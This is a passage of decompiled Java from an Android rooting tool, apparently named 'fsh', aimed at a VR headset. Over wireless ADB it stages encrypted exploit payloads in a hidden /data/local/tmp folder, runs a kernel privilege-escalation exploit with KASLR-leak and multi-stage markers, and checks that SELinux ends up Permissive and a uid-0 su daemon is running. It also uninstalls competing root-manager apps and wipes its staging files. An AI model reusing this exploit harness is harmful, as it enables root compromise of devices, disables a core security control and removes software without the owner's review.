            String strCombined = combined(adb("cd /data/local/tmp || exit 1\nchmod 0771 /data/local/tmp 2>/dev/null\nrm -f " + LEGACY_FILES + " 2>/dev/null\nrm -rf suclone rb 2>/dev/null\nmkdir -p .sx7k 2>/dev/null && chmod 0700 .sx7k 2>/dev/null\ncd .sx7k || exit 1\nrm -f kugel.log kugel.log.prev kugel_q2 ks.log ks_q2.log vec_monitor.log vec_monitor.done 2>/dev/null\n: > sxlog 2>/dev/null; chmod 644 sxlog 2>/dev/null\n" + chmodLines(profile) + hashLine(arrayList) + "sha256sum \"/data/local/tmp/" + profile.runner + "\" 2>/dev/null\necho STAGE_HASHED\n", 30000));
            if (strCombined.contains("STAGE_HASHED")) {
                return parseHashes(strCombined);
            }
            return null;
        } catch (Exception e) {
            return null;
        }
    }

    private static File prepareStage(Context context, Profile profile) throws IOException {
        File externalFilesDir = context.getExternalFilesDir(null);
        if (externalFilesDir == null) {
            throw new IOException("No external files folder is available.");
        }
        File file = new File(externalFilesDir, "stage");
        if (!file.exists() && !file.mkdirs()) {
            throw new IOException("Could not create " + file.getAbsolutePath());
        }
        for (String str : ASSETS) {
            byte[] bArrPayload = Vault.payload(context, profile.id, str);
            try {
                FileOutputStream fileOutputStream = new FileOutputStream(new File(file, str));
                try {
                    fileOutputStream.write(bArrPayload);
                    fileOutputStream.close();
                    Arrays.fill(bArrPayload, (byte) 0);
                } catch (Throwable th) {
                    try {
                        fileOutputStream.close();
                    } catch (Throwable th2) {
                        th.addSuppressed(th2);
                    }
                    throw th;
                }
            } catch (Throwable th3) {
                Arrays.fill(bArrPayload, (byte) 0);
                throw th3;
            }
        }
        return file;
    }

    private static String previousAttemptProblem(Map<String, String> map) {
        if ("0".equals(map.get("PREV_BRIDGE"))) {
            return ("0".equals(map.get("PREV_LOG")) || map.getOrDefault("PREV_RC", "").matches("EXPLOIT_RC=[0-9]+")) ? "" : "the last exploit did not exit by itself";
        }
        return "its root script may have partly run";
    }

    static void purgeManagers(Listener listener) {
        String strRootText = rootText("pm list packages 2>/dev/null | sed -n 's/^package://p' | grep -iE " + MGR_RE);
        ArrayList<String> arrayList = new ArrayList();
        for (String str : strRootText.split("\n")) {
            String strTrim = str.trim();
            if (strTrim.matches("[A-Za-z][A-Za-z0-9_]*(\\.[A-Za-z0-9_]+)+") && !strTrim.equals("lol.stripes.groot") && !strTrim.equals("com.stripes.bypass") && !arrayList.contains(strTrim)) {
                arrayList.add(strTrim);
            }
        }
        for (String str2 : arrayList) {
            note(listener, "  Removing " + str2 + " ...");
            rootText("pm uninstall " + str2 + " 2>&1");
            String strRootText2 = rootText("pm path " + str2 + " 2>/dev/null");
            if (!strRootText2.trim().isEmpty()) {
                rootText("pm uninstall --user 0 " + str2 + " 2>&1");
                strRootText2 = rootText("pm path " + str2 + " 2>/dev/null");
            }
            if (!strRootText2.trim().isEmpty()) {
                rootText("pm disable-user --user 0 " + str2 + " 2>&1");
            }
        }
        String strRootText3 = rootText("pm list packages 2>/dev/null | sed -n 's/^package://p' | grep -iE " + MGR_RE + " | tr '\\n' ' '");
        if (strRootText3.trim().isEmpty()) {
            return;
        }
        leftover = strRootText3.trim();
        note(listener, "  Root manager apps still installed: " + leftover);
    }

    private static void removeOldRunner(Context context) {
        try {
            for (String str : Vault.profileIds()) {
                Profile profile = Vault.profile(context, str);
                if (profile.runner.matches("[A-Za-z0-9._-]{1,48}")) {
                    rootText("rm -f " + sq("/data/local/tmp/" + profile.runner) + " 2>/dev/null");
                }
            }
        } catch (Exception e) {
        }
    }

    private static boolean renamedRuntimeRunning() {
        String strTrim = rootText("pidof kumperd 2>/dev/null").trim();
        return !strTrim.isEmpty() && strTrim.matches("[0-9 ]+");
    }

    private static String retryBlock(String str, Map<String, String> map, String str2) {
        if (!str2.equals(map.get("BOOT_ID"))) {
            return "The headset restarted during the try.";
        }
        if (!"Enforcing".equals(map.get("ENFORCE")) || !"1".equals(map.get("ENFORCE_RAW"))) {
            return "SELinux is not Enforcing any more. Restart the headset before a new try.";
        }
        for (String str3 : between(str, "PROCS_BEGIN", "PROCS_END").split("\n")) {
            if (str3.contains(RUNNER_CMD) || str3.contains(PROBE_CMD)) {
                return "Another fsh probe or exploit is still running. Wait, or restart the headset.";
            }
        }
        if (!str2.equals(map.get("APP_BOOT_MARKER"))) {
            return "";
        }
        String strPreviousAttemptProblem = previousAttemptProblem(map);
        return !strPreviousAttemptProblem.isEmpty() ? "The last try did not end cleanly (" + strPreviousAttemptProblem + "). Restart the headset before a new try." : "";
    }

    private static boolean rootActive(Map<String, String> map) {
        return map.getOrDefault("SHELL_ID", "").contains("uid=0") || map.getOrDefault("SU_ID", "").contains("uid=0");
    }

    private static String rootText(String str) {
        if (Adb.connected()) {
            try {
                WadbShellResult wadbShellResultShell = Adb.shell("su -c " + sq(str) + " 2>&1", 30000);
                String stderr = "";
                String stdout = wadbShellResultShell.getStdout() == null ? "" : wadbShellResultShell.getStdout();
                if (wadbShellResultShell.getStderr() != null) {
                    stderr = wadbShellResultShell.getStderr();
                }
                if (!stderr.isEmpty()) {
                    stdout = stdout + stderr;
                }
                if (wadbShellResultShell.getExitCode() == 0 || !stdout.trim().isEmpty()) {
                    return stdout;
                }
            } catch (Exception e) {
            }
        }
        return Shell.run(true, str).text;
    }

    static Result run(Context context, Listener listener) {
        Result result = new Result();
        leftover = "";
        wipeStage(context);
        try {
            try {
                if (!Vault.open(context)) {
                    throw new IOException("fsh's protected files could not be opened. Install the original APK again.");
                }
                if (!Adb.supported()) {
                    throw new IOException("Wireless debugging pairing needs Android 12 or later.");
                }
                if (!Adb.hasIdentity()) {
                    throw new IOException("fsh is not paired yet. Open Setup, turn on Wireless debugging and pair with the six-digit code.");
                }
                note(listener, "== Connecting to the headset's ADB shell ==");
                if (!Adb.ensureConnected(25000L)) {
                    throw new IOException("No ADB shell. Turn on Wireless debugging on the headset, then press Root again.");
                }
                flow(context, listener);
                result.ok = true;
                result.message = "Root is on. fsh's built-in KumperSU root is running." + leftoverNote();
                wipeStage(context);
                return result;
            } catch (AlreadyRoot e) {
                note(listener, "== Removing root manager apps ==");
                purgeManagers(listener);
                if (renamedRuntimeRunning()) {
                    result.ok = true;
                    result.message = "Root is already on for this boot." + leftoverNote();
                } else {
                    removeOldRunner(context);
                    result.ok = false;
                    result.message = "Root is still the previous build's runtime for this boot. Restart the headset, then press Root once to start the KumperSU runtime." + leftoverNote();
                    note(listener, "Stopped: " + result.message);
                }
            } catch (Exception e2) {
                result.ok = false;
                result.message = text(e2);
                note(listener, "Stopped: " + result.message);
            }
        } catch (Throwable th) {
            wipeStage(context);
            throw th;
        }
        return result;
    }

    private static String runStage(String str) throws IOException {
        WadbShellResult wadbShellResultAdb = adb("cd /data/local/tmp/.sx7k || exit 1\n" + str, 60000);
        String strCombined = combined(wadbShellResultAdb);
        if (strCombined.contains("CP_FAIL_") || wadbShellResultAdb.getExitCode() != 0) {
            throw new IOException("Staging failed on the headset: " + strCombined);
        }
        return strCombined;
    }

    private static String secs(long j) {
        return String.format(Locale.US, "%.1f", Double.valueOf(j / 1000.0d));
    }

    private static void setBootMarker(Listener listener, String str) throws IOException {
        WadbShellResult wadbShellResultAdb = adb("printf '%s\\n' '" + str + "' > /data/local/tmp/.sx7k/sxb || exit 1\ntest \"$(cat /data/local/tmp/.sx7k/sxb)\" = '" + str + "' || exit 1\necho BOOT_MARKER_SET\n", 10000);
        if (combined(wadbShellResultAdb).contains("BOOT_MARKER_SET") && wadbShellResultAdb.getExitCode() == 0) {
            note(listener, "  Boot marker set for this try.");
        } else {
            throw new IOException("Could not write the one-attempt boot marker: " + combined(wadbShellResultAdb));
        }
    }

    private static String sha256(File file) throws IOException {
        int i;
        try {
            MessageDigest messageDigest = MessageDigest.getInstance("SHA-256");
            FileInputStream fileInputStream = new FileInputStream(file);
            try {
                byte[] bArr = new byte[65536];
                while (true) {
                    int i2 = fileInputStream.read(bArr);
                    if (i2 <= 0) {
                        break;
                    }
                    messageDigest.update(bArr, 0, i2);
                }
                fileInputStream.close();
                StringBuilder sb = new StringBuilder();
                for (byte b : messageDigest.digest()) {
                    sb.append(String.format(Locale.US, "%02x", Byte.valueOf(b)));
                }
                return sb.toString();
            } catch (Throwable th) {
                try {
                    fileInputStream.close();
                } catch (Throwable th2) {
                    th.addSuppressed(th2);
                }
                throw th;
            }
        } catch (NoSuchAlgorithmException e) {
            throw new IOException("SHA-256 is not available");
        }
    }

    private static boolean shellCanRead(String str) {
        try {
            WadbShellResult wadbShellResultAdb = adb("test -r \"" + str + "/groot_run\" && test -r \"" + str + "/sl_core64\" && echo STAGE_READ", 10000);
            return wadbShellResultAdb.getExitCode() == 0 && wadbShellResultAdb.getStdout().contains("STAGE_READ");
        } catch (Exception e) {
            return false;
        }
    }

    private static String shellText(String str, int i) throws IOException {
        return combined(adb(str, i));
    }

    private static String sq(String str) {
        return "'" + str.replace("'", "'\\''") + "'";
    }

    private static void stageFiles(Listener listener, Profile profile, String str, Map<String, String> map) throws IOException {
        Map<String, String> mapPrepareAndHash = prepareAndHash(profile, map.keySet());
        ArrayList arrayList = new ArrayList();
        for (Map.Entry<String, String> entry : map.entrySet()) {
            String str2 = mapPrepareAndHash == null ? null : mapPrepareAndHash.get(entry.getKey());
            if (str2 == null || !str2.equalsIgnoreCase(entry.getValue())) {
                arrayList.add(entry.getKey());
            }
        }
        boolean zIsEmpty = arrayList.isEmpty();
        if (!arrayList.contains(profile.runner)) {
            arrayList.add(profile.runner);
        }
        if (zIsEmpty) {
            note(listener, "  Payload is already staged on the headset; " + (map.size() - 1) + " file hashes match. Refreshing the runner script.");
        }
        StringBuilder sb = new StringBuilder();
        for (String str3 : ASSETS) {
            String strDeviceName = deviceName(profile, str3);
            if (arrayList.contains(strDeviceName)) {
                String str4 = "cp \"" + str + "/" + str3 + "\" \"/data/local/tmp/.sx7k/" + strDeviceName + "\" || echo CP_FAIL_" + str3 + "\n";
                if ("groot_payload.sh".equals(str3)) {
                    str4 = str4 + "cp \"" + str + "/" + str3 + "\" \"/data/local/tmp/" + strDeviceName + "\" || echo CP_FAIL_ROOT_" + str3 + "\n";
                }
                if (sb.length() > 0 && sb.length() + str4.length() > 2600) {
                    runStage(sb.toString());
                    sb.setLength(0);
                }
                sb.append(str4);
            }
        }
        if (sb.length() > 0) {
            runStage(sb.toString());
        }
        String strRunStage = runStage(chmodLines(profile) + hashLine(map.keySet()) + "cmp -s \"/data/local/tmp/.sx7k/" + profile.runner + "\" \"/data/local/tmp/" + profile.runner + "\" || echo CP_FAIL_ROOTCOPY\necho STAGE_COPIED\n");
        if (!strRunStage.contains("STAGE_COPIED")) {
            throw new IOException("Staging failed on the headset: " + strRunStage);
        }
        Map<String, String> hashes = parseHashes(strRunStage);
        for (Map.Entry<String, String> entry2 : map.entrySet()) {
            String str5 = hashes.get(entry2.getKey());
            if (str5 == null || !str5.equalsIgnoreCase(entry2.getValue())) {
                throw new IOException("Staged file " + entry2.getKey() + " does not match the APK (got '" + str5 + "').");
            }
        }
        note(listener, "  " + arrayList.size() + " of " + ASSETS.length + " payload files copied to the hidden stage folder; all hashes match.");
    }

    private static String stageToDownloads(Context context, Profile profile) throws IOException {
        ContentResolver contentResolver = context.getContentResolver();
        String str = Environment.DIRECTORY_DOWNLOADS + "/fsh/";
        for (String str2 : ASSETS) {
            try {
                contentResolver.delete(MediaStore.Downloads.EXTERNAL_CONTENT_URI, "_display_name=? AND relative_path=?", new String[]{str2, str});
            } catch (Exception e) {
            }
            ContentValues contentValues = new ContentValues();
            contentValues.put("_display_name", str2);
            contentValues.put("mime_type", "application/octet-stream");
            contentValues.put("relative_path", str);
            contentValues.put("is_pending", (Integer) 1);
            Uri uriInsert = contentResolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, contentValues);
            if (uriInsert == null) {
                throw new IOException("Could not create a Downloads entry for " + str2);
            }
            byte[] bArrPayload = Vault.payload(context, profile.id, str2);
            try {
                OutputStream outputStreamOpenOutputStream = contentResolver.openOutputStream(uriInsert);
                if (outputStreamOpenOutputStream == null) {
                    throw new IOException("Could not open a Downloads file for " + str2);
                }
                try {
                    outputStreamOpenOutputStream.write(bArrPayload);
                    if (outputStreamOpenOutputStream != null) {
                        outputStreamOpenOutputStream.close();
                    }
                    Arrays.fill(bArrPayload, (byte) 0);
                    ContentValues contentValues2 = new ContentValues();
                    contentValues2.put("is_pending", (Integer) 0);
                    contentResolver.update(uriInsert, contentValues2, null, null);
                } catch (Throwable th) {
                    if (outputStreamOpenOutputStream != null) {
                        try {
                            outputStreamOpenOutputStream.close();
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                        }
                    }
                    throw th;
                }
            } catch (Throwable th3) {
                Arrays.fill(bArrPayload, (byte) 0);
                throw th3;
            }
        }
        return "/sdcard/" + Environment.DIRECTORY_DOWNLOADS + "/fsh";
    }

    private static String tail(String str, int i) {
        String[] strArrSplit = str.split("\n");
        StringBuilder sb = new StringBuilder();
        for (int iMax = Math.max(0, strArrSplit.length - i); iMax < strArrSplit.length; iMax++) {
            if (!strArrSplit[iMax].trim().isEmpty()) {
                sb.append(strArrSplit[iMax]).append('\n');
            }
        }
        return sb.toString().trim();
    }

    private static String text(Throwable th) {
        String message = th.getMessage();
        return (message == null || message.isEmpty()) ? th.getClass().getSimpleName() : message;
    }

    private static void verify(String str, Profile profile) throws IOException {
        IOException e = null;
        for (int i = 1; i <= 3; i++) {
            try {
                verifyOnce(str, profile);
                return;
            } catch (IOException e2) {
                e = e2;
                String strText = text(e);
                boolean z = (strText.contains("No ADB shell") || strText.contains("Could not read the result over ADB") || strText.contains("headset restarted")) ? false : true;
                if (i >= 3 || !z) {
                    break;
                }
                pause(600L);
            }
        }
        throw e;
    }

    private static void verifyOnce(String str, Profile profile) throws IOException {
        String str2 = "echo ===META_BEGIN===\necho BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)\necho ENFORCE=$(getenforce)\necho ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)\necho ROOT_MGR_PKGS=$(pm list packages 2>/dev/null | grep -iE " + MGR_RE + " | tr '\\n' ' ')\nls -l /system/bin/su /system/bin/kumper 2>/dev/null\necho ===META_END===\necho ===RESULT_BEGIN===\ncat /data/local/tmp/.sx7k/sxres 2>/dev/null\necho ===RESULT_END===\necho ===PAYLOAD_RESULT_BEGIN===\ncat /data/local/tmp/.sx7k/sxpay 2>/dev/null\necho ===PAYLOAD_RESULT_END===\necho ===SESSION_LOG_BEGIN===\ngrep -F -e SESSION_DONE -e app_uid_su=0 -e app_uid_su_rc=0 -e root_backend=kumper -e 'FINAL_ENFORCE=Permissive raw=0' /data/local/tmp/.sx7k/sxlog 2>/dev/null | tail -n 40\necho ===SESSION_LOG_END===\n";
        String strCombined = null;
        IOException e = null;
        for (int i = 0; i < 2 && strCombined == null; i++) {
            try {
                strCombined = combined(adb(str2, 30000));
            } catch (IOException e2) {
                e = e2;
                try {
                    Thread.sleep(400L);
                } catch (InterruptedException e3) {
                    Thread.currentThread().interrupt();
                }
            }
        }
        if (strCombined == null) {
            throw new IOException("Could not read the result over ADB: " + (e == null ? "no output" : text(e)));
        }
        String strBetween = between(strCombined, "===META_BEGIN===", "===META_END===");
        if (!str.equals(marked(strBetween, "BOOT_ID"))) {
            throw new IOException("The headset restarted during the run. Try again on the new boot.");
        }
        if (!"Permissive".equals(marked(strBetween, "ENFORCE")) || !"0".equals(marked(strBetween, "ENFORCE_RAW"))) {
            throw new IOException("SELinux is not Permissive after the run (getenforce=" + marked(strBetween, "ENFORCE") + ").");
        }
        String strMarked = marked(strBetween, "ROOT_MGR_PKGS");
        if (!strMarked.isEmpty()) {
            leftover = strMarked;
        }
        if (!strBetween.contains("/system/bin/su") || !strBetween.contains("/system/bin/kumper")) {
            throw new IOException("The /system/bin/su link of the KumperSU runtime is missing:\n" + strBetween);
        }
        String strBetween2 = between(strCombined, "===RESULT_BEGIN===", "===RESULT_END===");
        String[] strArr = {"ROOTBEER_RESULT=1", "payload_rc=0", "enforce=0", "root_backend=kumper"};
        for (int i2 = 0; i2 < 4; i2++) {
            String str3 = strArr[i2];
            if (!Pattern.compile("(?m)^" + Pattern.quote(str3) + "$").matcher(strBetween2).find()) {
                throw new IOException("The root result file is missing '" + str3 + "':\n" + strBetween2);
            }
        }
        String strBetween3 = between(strCombined, "===PAYLOAD_RESULT_BEGIN===", "===PAYLOAD_RESULT_END===");
        if (!Pattern.compile("(?m)^sl_kumper=(ok|already_active)").matcher(strBetween3).find()) {
            throw new IOException("The built-in KumperSU runtime did not report success:\n" + strBetween3);
        }
        if (!Pattern.compile("(?m)^sl_kumper_app=none$").matcher(strBetween3).find() && leftover.isEmpty()) {
            Matcher matcher = Pattern.compile("(?m)^sl_kumper_app=present pkg=(.*)$").matcher(strBetween3);
            leftover = matcher.find() ? matcher.group(1).trim() : "unknown package";
        }
        String strBetween4 = between(strCombined, "===SESSION_LOG_BEGIN===", "===SESSION_LOG_END===");
        String[] strArr2 = {"SESSION_DONE", "app_uid_su=0", "app_uid_su_rc=0", "root_backend=kumper", "FINAL_ENFORCE=Permissive raw=0"};
        for (int i3 = 0; i3 < MAX_TRIES; i3++) {
            String str4 = strArr2[i3];
            if (!strBetween4.contains(str4)) {
                throw new IOException("The session log is missing '" + str4 + "'. Last lines:\n" + tail(strBetween4, 25));
            }
        }
        try {
            String strCombined2 = combined(adb("su -c 'id; getenforce; pidof kumperd; /debug_ramdisk/kumper64 -c' 2>&1", 30000));
            if (!strCombined2.contains("uid=0(root)") || !strCombined2.contains("context=u:r:kumper:s0")) {
                throw new IOException("su did not answer as uid 0 in the root context:\n" + strCombined2);
            }
            boolean z = false;
            for (String str5 : strCombined2.split("\n")) {
                if (str5.trim().matches("\\d+(\\s+\\d+)*")) {
                    z = true;
                }
            }
            if (!z) {
                throw new IOException("The root daemon is not running:\n" + strCombined2);
            }
            if (!strCombined2.contains(profile.code)) {
                throw new IOException("The root build is not the expected one:\n" + strCombined2);
            }
        } catch (IOException e4) {
            throw new IOException("Could not ask su: " + text(e4));
        }
    }

    private static String waitForFinish(Listener listener) throws IOException {
        int i;
        long jCurrentTimeMillis = System.currentTimeMillis() + 900000;
        long j = 0;
        int i2 = 0;
        while (System.currentTimeMillis() < jCurrentTimeMillis) {
            long jCurrentTimeMillis2 = System.currentTimeMillis();
            try {
                if (!Adb.connected()) {
                    Adb.ensureConnected(10000L);
                }
                String strCombined = combined(adb("grep -c GROOT_BRIDGE_DONE /data/local/tmp/.sx7k/sxexp 2>/dev/null\ngrep -q 'GROOT_BRIDGE_START' /data/local/tmp/.sx7k/sxexp 2>/dev/null && echo BRIDGE_STARTED\ngrep -q 'EXPLOIT_RC=' /data/local/tmp/.sx7k/sxexp 2>/dev/null && echo EXPLOIT_RC_FOUND\n", 15000));
                try {
                    i = Integer.parseInt(strCombined.isEmpty() ? "" : strCombined.split("\n")[0].trim());
                } catch (NumberFormatException e) {
                    i = 0;
                }
                boolean zContains = strCombined.contains("EXPLOIT_RC_FOUND");
                boolean zContains2 = strCombined.contains("BRIDGE_STARTED");
                if (i > 0) {
                    return combined(adb("grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null\necho WAIT_DONE\n", 30000));
                }
                if (zContains) {
                    if (j == 0) {
                        j = jCurrentTimeMillis2;
                    }
                    if (jCurrentTimeMillis2 - j >= (zContains2 ? 300000L : 3000L)) {
                        return combined(adb("grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null\necho WAIT_DONE\n", 30000));
                    }
                } else {
                    int i3 = i2 + 1;
                    try {
                        if (i2 % 10 == 0) {
                            note(listener, "  Exploit still running...");
                        }
                        i2 = i3;
                        j = 0;
                    } catch (Exception e2) {
                        i2 = i3;
                        j = 0;
                    }
                }
                try {
                    Thread.sleep(300L);
                } catch (InterruptedException e3) {
                    Thread.currentThread().interrupt();
                }
            } catch (Exception e4) {
            }
        }
        throw new IOException("The exploit did not finish within 15 minutes. Restart the headset and try again.");
    }

    private static void wakeDisplay(boolean z) {
        if (z) {
            try {
                adb("input keyevent 224 >/dev/null 2>&1\n", 15000);
            } catch (IOException e) {
            }
        }
    }

    static void wipeStage(Context context) {
        try {
            File externalFilesDir = context.getExternalFilesDir(null);
            if (externalFilesDir != null) {
                deleteTree(new File(externalFilesDir, "stage"));
            }
        } catch (Exception e) {
        }
        try {
            ContentResolver contentResolver = context.getContentResolver();
            String[] strArr = {"fsh", "KumperSU"};
            for (int i = 0; i < 2; i++) {
                String str = Environment.DIRECTORY_DOWNLOADS + "/" + strArr[i] + "/";
                for (String str2 : ASSETS) {
                    try {
                        contentResolver.delete(MediaStore.Downloads.EXTERNAL_CONTENT_URI, "_display_name=? AND relative_path=?", new String[]{str2, str});
                    } catch (Exception e2) {
                    }
                }
            }
        } catch (Exception e3) {
        }
    }
}